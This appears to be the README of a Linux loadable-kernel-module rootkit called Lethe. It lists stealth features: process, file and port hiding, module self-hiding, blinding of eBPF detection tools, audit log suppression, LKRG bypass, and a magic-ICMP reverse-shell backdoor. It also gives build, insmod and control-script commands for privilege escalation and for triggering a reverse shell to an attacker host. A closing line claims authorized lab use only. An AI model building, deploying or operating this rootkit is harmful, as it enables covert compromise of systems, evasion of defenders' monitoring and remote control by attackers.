# Lethe

Linux LKM rootkit. ftrace hook engine, kretprobe, DKOM, x86-64.

## features

- PID / file / port hiding via ftrace hooks and kretprobe
- Dynamic PID hiding via signal (`SIGPWR` to hide, `SIGURG` to unhide)
- Module self-hide (DKOM list splice)
- `/proc` stat, schedstat, loadavg, kallsyms filtering
- BPF context shim (kretprobe on `bpf_get_current_task`), blinds eBPF-based detection tools
- Audit log suppression
- Network port hiding (seq, INET_DIAG, tpacket, raw)
- LKRG bypass via `p_ro` symbol
- Magic ICMP backdoor (reverse shell trigger)
- Temporal hook window (ms-level jitter via `usecs_to_jiffies`)

## build

```sh
make KBUILD_MODPOST_WARN=1
```

## load

```sh
sudo insmod lethe.ko [hide_port=4444]
```

## usage

```sh
# hide a PID at runtime
python3 cmd.py hide <PID>

# unhide a PID
python3 cmd.py unhide <PID>

# privilege escalation for caller
python3 cmd.py root <PID>

# reverse shell trigger
python3 cmd.py shell <target-ip> <lhost> <lport>
```

> **Authorized lab use only.** For use only on systems you own or have explicit authorization to test.
